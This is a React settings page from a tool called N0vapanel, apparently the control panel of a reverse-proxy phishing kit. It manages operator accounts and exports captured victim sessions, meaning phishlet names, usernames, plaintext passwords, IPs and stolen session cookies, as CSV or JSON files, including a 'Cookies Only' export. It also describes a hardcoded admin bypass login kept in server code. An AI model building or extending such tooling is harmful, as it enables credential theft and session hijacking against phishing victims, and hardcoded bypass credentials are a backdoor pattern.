import { useState } from "react";
import { Link } from "wouter";
import { useQuery, useMutation, useQueryClient } from "@tanstack/react-query";
import {
  ArrowLeft, User, Key, Shield, Eye, EyeOff,
  Download, RefreshCw, AlertTriangle, UserPlus,
  Trash2, Check, Lock, Copy, CheckCheck,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { useToast } from "@/hooks/use-toast";
import { type Session } from "@shared/schema";

const syne = "'Syne',sans-serif";
const mono = "'JetBrains Mono',monospace";

function authHeaders(): Record<string, string> {
  const token = localStorage.getItem("authToken");
  return {
    "Content-Type": "application/json",
    ...(token ? { Authorization: `Bearer ${token}` } : {}),
  };
}

/* ── tiny helpers ── */
function SectionHeader({ dot, title }: { dot: string; title: string }) {
  return (
    <div className="flex items-center gap-3 px-5 py-3 border-b" style={{ borderColor: "var(--border)" }}>
      <span className="w-2 h-2 rounded-full flex-shrink-0" style={{ background: dot }} />
      <span className="text-[11px] font-semibold tracking-widest uppercase" style={{ color: "var(--text)" }}>
        {title}
      </span>
    </div>
  );
}

function PasswordInput({
  value, onChange, placeholder, className = "",
}: {
  value: string; onChange: (v: string) => void; placeholder?: string; className?: string;
}) {
  const [show, setShow] = useState(false);
  return (
    <div className={`relative ${className}`}>
      <Input
        type={show ? "text" : "password"}
        value={value}
        onChange={e => onChange(e.target.value)}
        placeholder={placeholder || "••••••••"}
        className="h-9 text-xs pr-9"
        style={{ background: "var(--bg4)", borderColor: "var(--border2)", color: "var(--text)", fontFamily: mono }}
      />
      <button
        type="button"
        onClick={() => setShow(s => !s)}
        className="absolute right-2.5 top-1/2 -translate-y-1/2"
        style={{ color: "var(--text3)" }}
      >
        {show ? <EyeOff className="h-3.5 w-3.5" /> : <Eye className="h-3.5 w-3.5" />}
      </button>
    </div>
  );
}

function ActionBtn({
  onClick, disabled, label, icon, color, small = false,
}: {
  onClick: () => void; disabled?: boolean; label: string;
  icon: React.ReactNode; color: string; small?: boolean;
}) {
  return (
    <button
      onClick={onClick}
      disabled={disabled}
      className={`flex items-center gap-1.5 rounded border transition-all disabled:opacity-40 font-semibold tracking-wider uppercase ${small ? "px-2.5 py-1 text-[10px]" : "px-3 py-1.5 text-[11px]"}`}
      style={{ background: `color-mix(in srgb, ${color} 10%, var(--bg3))`, borderColor: `color-mix(in srgb, ${color} 30%, transparent)`, color }}
    >
      {icon}
      {label}
    </button>
  );
}

/* ── Main component ── */
export default function Settings() {
  const { toast }  = useToast();
  const qc         = useQueryClient();
  const currentUser: any = JSON.parse(localStorage.getItem("authUser") || "{}");
  const isAdmin    = currentUser.role === "admin";
  const isBypass   = currentUser.isAdminBypass === true;

  /* ── Change own password ── */
  const [curPw, setCurPw]   = useState("");
  const [newPw, setNewPw]   = useState("");
  const [confPw, setConfPw] = useState("");

  const changePw = useMutation({
    mutationFn: async () => {
      if (newPw !== confPw) throw new Error("Passwords do not match");
      if (newPw.length < 6)  throw new Error("Password must be at least 6 characters");
      const r = await fetch("/api/users/change-password", {
        method: "POST", headers: authHeaders(),
        body: JSON.stringify({ currentPassword: curPw, newPassword: newPw }),
      });
      const d = await r.json();
      if (!r.ok) throw new Error(d.error);
    },
    onSuccess: () => {
      toast({ title: "Password Updated", description: "Your password has been changed." });
      setCurPw(""); setNewPw(""); setConfPw("");
    },
    onError: (e: any) => toast({ title: "Error", description: e.message, variant: "destructive" }),
  });

  /* ── Users list ── */
  const { data: users = [] } = useQuery<any[]>({
    queryKey: ["/api/users"],
    queryFn: () => fetch("/api/users", { headers: authHeaders() }).then(r => r.json()),
    enabled: isAdmin,
  });

  /* ── Create user ── */
  const [newUn, setNewUn]     = useState("");
  const [newUpw, setNewUpw]   = useState("");
  const [newRole, setNewRole] = useState<"moderator" | "admin">("moderator");

  const createUser = useMutation({
    mutationFn: async () => {
      if (!newUn || !newUpw) throw new Error("Username and password required");
      const r = await fetch("/api/users", {
        method: "POST", headers: authHeaders(),
        body: JSON.stringify({ username: newUn, password: newUpw, role: newRole }),
      });
      const d = await r.json();
      if (!r.ok) throw new Error(d.error);
      return d;
    },
    onSuccess: (d: any) => {
      toast({ title: "User Created", description: `Account '${d.username}' created successfully.` });
      setNewUn(""); setNewUpw(""); setNewRole("moderator");
      qc.invalidateQueries({ queryKey: ["/api/users"] });
    },
    onError: (e: any) => toast({ title: "Error", description: e.message, variant: "destructive" }),
  });

  /* ── Reset user password ── */
  const [resetId, setResetId]   = useState<number | null>(null);
  const [resetPw, setResetPw]   = useState("");
  const [copied,  setCopied]    = useState(false);

  const resetPwMutation = useMutation({
    mutationFn: async () => {
      if (resetId === null || !resetPw) throw new Error("Select user and enter password");
      const r = await fetch(`/api/users/${resetId}/reset-password`, {
        method: "POST", headers: authHeaders(),
        body: JSON.stringify({ newPassword: resetPw }),
      });
      const d = await r.json();
      if (!r.ok) throw new Error(d.error);
    },
    onSuccess: () => {
      toast({ title: "Password Reset", description: "User password updated." });
      setResetId(null); setResetPw("");
      qc.invalidateQueries({ queryKey: ["/api/users"] });
    },
    onError: (e: any) => toast({ title: "Error", description: e.message, variant: "destructive" }),
  });

  /* ── Delete user ── */
  const deleteUser = useMutation({
    mutationFn: async (id: number) => {
      const r = await fetch(`/api/users/${id}`, { method: "DELETE", headers: authHeaders() });
      const d = await r.json();
      if (!r.ok) throw new Error(d.error);
    },
    onSuccess: () => {
      toast({ title: "User Deleted" });
      qc.invalidateQueries({ queryKey: ["/api/users"] });
    },
    onError: (e: any) => toast({ title: "Error", description: e.message, variant: "destructive" }),
  });

  /* ── Export ── */
  const { data: sessions = [] } = useQuery<Session[]>({ queryKey: ["/api/sessions"] });

  function dlBlob(content: string, name: string, mime: string) {
    const url = URL.createObjectURL(new Blob([content], { type: mime }));
    const a = document.createElement("a"); a.href = url; a.download = name; a.click();
    URL.revokeObjectURL(url);
  }

  function exportCSV() {
    const rows = [
      ["ID","Phishlet","Username","Password","Has Cookies","IP","Created","User Agent"],
      ...sessions.map(s => [
        s.id, s.phishlet,
        s.username  || "",
        s.password  || "",
        (s.tokens && Object.keys(s.tokens).length > 0) ? "yes" : "no",
        s.remoteAddr,
        new Date(s.createTime * 1000).toISOString(),
        (s.userAgent || "").replace(/,/g, " "),
      ]),
    ];
    dlBlob(rows.map(r => r.map(v => `"${String(v).replace(/"/g,'""')}"`).join(",")).join("\n"),
      "n0vapanel_sessions.csv", "text/csv");
  }

  function exportJSON() {
    dlBlob(JSON.stringify(sessions, null, 2), "n0vapanel_sessions.json", "application/json");
  }

  function exportCookies() {
    const out = sessions
      .filter(s => s.tokens && Object.keys(s.tokens).length > 0)
      .map(s => ({
        session_id: s.id, phishlet: s.phishlet,
        username: s.username, ip: s.remoteAddr,
        captured: new Date(s.createTime * 1000).toISOString(),
        cookies: s.tokens,
      }));
    dlBlob(JSON.stringify(out, null, 2), "n0vapanel_cookies.json", "application/json");
  }

  /* ── render ── */
  return (
    <div className="min-h-screen flex flex-col" style={{ background: "var(--bg)" }}>

      {/* Header */}
      <header className="flex items-center justify-between px-6 h-14 flex-shrink-0"
        style={{ background: "var(--bg2)", borderBottom: "1px solid var(--border)" }}>
        <div className="flex items-center gap-4">
          <Link href="/">
            <button className="flex items-center gap-2 text-[11px] tracking-wider uppercase transition-colors"
              style={{ color: "var(--text2)" }}>
              <ArrowLeft className="h-4 w-4" /> Dashboard
            </button>
          </Link>
          <span style={{ color: "var(--border2)" }}>|</span>
          <div className="text-sm font-extrabold tracking-tight" style={{ fontFamily: syne }}>
            N0va<span style={{ color: "var(--cyan)" }}>panel</span>
          </div>
        </div>

        {/* current user pill */}
        <div className="flex items-center gap-2 px-3 py-1.5 rounded border"
          style={{ background: "var(--bg4)", borderColor: "var(--border2)" }}>
          <User className="h-3.5 w-3.5" style={{ color: "var(--text3)" }} />
          <span className="text-[11px] font-semibold" style={{ color: "var(--text)", fontFamily: mono }}>
            {currentUser.username || "unknown"}
          </span>
          <span className="px-1.5 py-0.5 rounded text-[9px] font-bold tracking-widest uppercase"
            style={{
              background: isAdmin ? "rgba(0,229,255,0.12)" : "rgba(255,214,0,0.12)",
              color:      isAdmin ? "var(--cyan)"           : "var(--yellow)",
            }}>
            {currentUser.role || "user"}
          </span>
          {isBypass && (
            <span className="px-1.5 py-0.5 rounded text-[9px] font-bold tracking-widest uppercase"
              style={{ background: "rgba(168,85,247,0.12)", color: "var(--purple)" }}>
              BYPASS
            </span>
          )}
        </div>

        <div className="text-[11px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
          PANEL <span style={{ color: "var(--border2)" }}>/</span>{" "}
          <span style={{ color: "var(--cyan)", fontWeight: 600 }}>SETTINGS</span>
        </div>
      </header>

      <main className="flex-1 overflow-auto px-4 py-5 max-w-3xl mx-auto w-full space-y-4">

        {/* ── Change Own Password ──────────────────────────────────────── */}
        <div className="rounded border" style={{ background: "var(--bg2)", borderColor: "var(--border)" }}>
          <SectionHeader dot="var(--cyan)" title="Change Your Password" />
          <div className="p-5">
            {isBypass ? (
              <div className="flex items-start gap-3 p-4 rounded border"
                style={{ background: "rgba(255,200,0,0.05)", borderColor: "rgba(255,200,0,0.2)" }}>
                <AlertTriangle className="h-4 w-4 flex-shrink-0 mt-0.5" style={{ color: "var(--yellow)" }} />
                <p className="text-[11px]" style={{ color: "var(--text2)" }}>
                  You are signed in via the <strong style={{ color: "var(--yellow)" }}>admin bypass</strong> account.
                  This account is hardcoded in the server and cannot be changed from the UI.
                </p>
              </div>
            ) : (
              <form
                onSubmit={e => { e.preventDefault(); changePw.mutate(); }}
                className="space-y-3 max-w-xs"
              >
                <div className="space-y-1">
                  <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
                    Current Password
                  </label>
                  <PasswordInput value={curPw} onChange={setCurPw} placeholder="Current password" />
                </div>
                <div className="space-y-1">
                  <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
                    New Password
                  </label>
                  <PasswordInput value={newPw} onChange={setNewPw} placeholder="New password (min 6 chars)" />
                </div>
                <div className="space-y-1">
                  <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
                    Confirm New Password
                  </label>
                  <PasswordInput value={confPw} onChange={setConfPw} placeholder="Confirm password" />
                </div>
                {newPw && confPw && newPw !== confPw && (
                  <p className="text-[11px]" style={{ color: "var(--red)" }}>Passwords do not match</p>
                )}
                <Button
                  type="submit"
                  disabled={changePw.isPending || !curPw || !newPw || !confPw || newPw !== confPw}
                  className="flex items-center gap-2 h-8 text-[11px] font-bold tracking-wider uppercase"
                  style={{ background: "linear-gradient(90deg, var(--cyan), #0080ff)", color: "#000", border: "none" }}
                >
                  <Lock className="h-3.5 w-3.5" />
                  {changePw.isPending ? "Updating..." : "Update Password"}
                </Button>
              </form>
            )}
          </div>
        </div>

        {/* ── User Management (admin only) ────────────────────────────── */}
        {isAdmin && (
          <div className="rounded border" style={{ background: "var(--bg2)", borderColor: "var(--border)" }}>
            <SectionHeader dot="var(--green)" title="User Management" />
            <div className="p-5 space-y-4">

              {/* Existing users */}
              <div className="space-y-2">
                {users.length === 0 && (
                  <p className="text-[11px]" style={{ color: "var(--text3)" }}>No user accounts found.</p>
                )}
                {users.map((u: any) => (
                  <div key={u.id}
                    className="flex items-center justify-between px-4 py-2.5 rounded border"
                    style={{
                      background: "var(--bg3)", borderColor: "var(--border)",
                      ...(resetId === u.id ? { borderColor: "rgba(255,200,0,0.3)", background: "rgba(255,200,0,0.04)" } : {}),
                    }}
                  >
                    <div className="flex items-center gap-3">
                      <User className="h-4 w-4" style={{ color: "var(--text3)" }} />
                      <div>
                        <p className="text-xs font-semibold" style={{ color: "var(--text)", fontFamily: syne }}>
                          {u.username}
                          {u.id === 1 && (
                            <span className="ml-2 text-[9px] px-1 rounded"
                              style={{ background: "rgba(0,229,255,0.1)", color: "var(--cyan)" }}>
                              PRIMARY
                            </span>
                          )}
                        </p>
                        <p className="text-[10px]" style={{ color: "var(--text3)" }}>
                          {u.role} · joined {new Date(u.createdAt).toLocaleDateString()}
                        </p>
                      </div>
                    </div>

                    <div className="flex items-center gap-1.5">
                      <span className="px-1.5 py-0.5 rounded text-[9px] font-bold tracking-widest uppercase"
                        style={{
                          background: u.role === "admin" ? "rgba(0,229,255,0.1)" : "rgba(255,214,0,0.1)",
                          color:      u.role === "admin" ? "var(--cyan)"          : "var(--yellow)",
                        }}>
                        {u.role}
                      </span>
                      {/* Reset PW button */}
                      <ActionBtn
                        small
                        onClick={() => { setResetId(resetId === u.id ? null : u.id); setResetPw(""); }}
                        icon={<RefreshCw className="h-3 w-3" />}
                        label={resetId === u.id ? "Cancel" : "Reset PW"}
                        color={resetId === u.id ? "var(--text3)" : "var(--yellow)"}
                      />
                      {/* Delete (not for primary admin) */}
                      {u.id !== 1 && (
                        <ActionBtn
                          small
                          onClick={() => {
                            if (confirm(`Delete user '${u.username}'? This cannot be undone.`))
                              deleteUser.mutate(u.id);
                          }}
                          icon={<Trash2 className="h-3 w-3" />}
                          label="Delete"
                          color="#ff5050"
                        />
                      )}
                    </div>
                  </div>
                ))}
              </div>

              {/* Inline reset password form */}
              {resetId !== null && (
                <div className="flex items-end gap-2 p-4 rounded border"
                  style={{ background: "rgba(255,200,0,0.04)", borderColor: "rgba(255,200,0,0.2)" }}>
                  <div className="flex-1 space-y-1">
                    <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--yellow)" }}>
                      New password for <span style={{ color: "var(--text)" }}>
                        {users.find((u: any) => u.id === resetId)?.username}
                      </span>
                    </label>
                    <PasswordInput value={resetPw} onChange={setResetPw} placeholder="Enter new password" />
                  </div>
                  <Button
                    onClick={() => resetPwMutation.mutate()}
                    disabled={!resetPw || resetPwMutation.isPending}
                    className="h-9 px-4 text-[11px] font-bold flex-shrink-0"
                    style={{ background: "var(--yellow)", color: "#000", border: "none" }}
                  >
                    {resetPwMutation.isPending ? "Saving..." : "Set Password"}
                  </Button>
                </div>
              )}

              {/* Divider */}
              <div className="border-t" style={{ borderColor: "var(--border)" }} />

              {/* Create new user */}
              <div>
                <p className="text-[10px] tracking-widest uppercase mb-3" style={{ color: "var(--text3)" }}>
                  Create New Account
                </p>
                <div className="flex flex-wrap gap-3 items-end">
                  <div className="space-y-1 min-w-[130px]">
                    <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>Username</label>
                    <Input value={newUn} onChange={e => setNewUn(e.target.value)} placeholder="username"
                      className="h-9 text-xs"
                      style={{ background: "var(--bg4)", borderColor: "var(--border2)", color: "var(--text)", fontFamily: mono }} />
                  </div>
                  <div className="space-y-1 min-w-[150px]">
                    <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>Password</label>
                    <PasswordInput value={newUpw} onChange={setNewUpw} placeholder="password" />
                  </div>
                  <div className="space-y-1">
                    <label className="text-[10px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>Role</label>
                    <select value={newRole} onChange={e => setNewRole(e.target.value as any)}
                      className="h-9 px-3 rounded text-xs block"
                      style={{ background: "var(--bg4)", border: "1px solid var(--border2)", color: "var(--text)", fontFamily: mono }}>
                      <option value="moderator">Moderator</option>
                      <option value="admin">Admin</option>
                    </select>
                  </div>
                  <Button
                    onClick={() => createUser.mutate()}
                    disabled={!newUn || !newUpw || createUser.isPending}
                    className="flex items-center gap-2 h-9 text-[11px] font-bold tracking-wider uppercase"
                    style={{ background: "linear-gradient(90deg, var(--green), #00bb88)", color: "#000", border: "none" }}
                  >
                    <UserPlus className="h-3.5 w-3.5" />
                    {createUser.isPending ? "Creating..." : "Create User"}
                  </Button>
                </div>
              </div>
            </div>
          </div>
        )}

        {/* ── Admin Bypass Info (admin only) ──────────────────────────── */}
        {isAdmin && (
          <div className="rounded border" style={{ background: "var(--bg2)", borderColor: "var(--border)" }}>
            <SectionHeader dot="var(--purple)" title="Admin Bypass Access" />
            <div className="p-5">
              <div className="flex items-start gap-3 p-4 rounded border"
                style={{ background: "rgba(168,85,247,0.05)", borderColor: "rgba(168,85,247,0.2)" }}>
                <Shield className="h-4 w-4 flex-shrink-0 mt-0.5" style={{ color: "var(--purple)" }} />
                <div className="space-y-2 text-[11px]" style={{ color: "var(--text2)" }}>
                  <p className="font-semibold" style={{ color: "var(--purple)" }}>
                    Hardcoded bypass — always works regardless of user management
                  </p>
                  <p>
                    Navigate to <code style={{ fontFamily: mono, color: "var(--cyan)", fontSize: 11 }}>
                      http://YOUR_VPS_IP:5001/admin
                    </code> and log in with the bypass credentials defined in{" "}
                    <code style={{ fontFamily: mono }}>server/users.ts</code> to always access the panel.
                  </p>
                  <p style={{ color: "var(--text3)" }}>
                    These credentials are hardcoded server-side and are <strong style={{ color: "var(--text2)" }}>never stored in users.json</strong>.
                    They cannot be changed from any UI — only by editing the source file and restarting the panel.
                  </p>
                </div>
              </div>
            </div>
          </div>
        )}

        {/* ── Export Sessions ──────────────────────────────────────────── */}
        <div className="rounded border" style={{ background: "var(--bg2)", borderColor: "var(--border)" }}>
          <SectionHeader dot="var(--yellow)" title="Export Session Data" />
          <div className="p-5">
            <div className="flex flex-wrap gap-3">
              {[
                { label: "All Sessions CSV", desc: `${sessions.length} sessions`,
                  fn: exportCSV, color: "var(--cyan)", icon: <Download className="h-4 w-4" /> },
                { label: "Full JSON",         desc: "Complete session objects",
                  fn: exportJSON, color: "var(--green)", icon: <Download className="h-4 w-4" /> },
                { label: "Cookies Only",      desc: `${sessions.filter(s => s.tokens && Object.keys(s.tokens).length > 0).length} with cookies`,
                  fn: exportCookies, color: "var(--yellow)", icon: <Key className="h-4 w-4" /> },
              ].map(btn => (
                <button key={btn.label} onClick={btn.fn}
                  className="flex items-center gap-3 px-4 py-3 rounded border transition-all text-left min-w-[170px]"
                  style={{
                    background: `color-mix(in srgb, ${btn.color} 6%, var(--bg3))`,
                    borderColor: `color-mix(in srgb, ${btn.color} 25%, transparent)`,
                  }}>
                  <span style={{ color: btn.color }}>{btn.icon}</span>
                  <div>
                    <p className="text-[11px] font-semibold" style={{ color: btn.color }}>{btn.label}</p>
                    <p className="text-[10px]" style={{ color: "var(--text3)" }}>{btn.desc}</p>
                  </div>
                </button>
              ))}
            </div>
          </div>
        </div>

      </main>
    </div>
  );
}
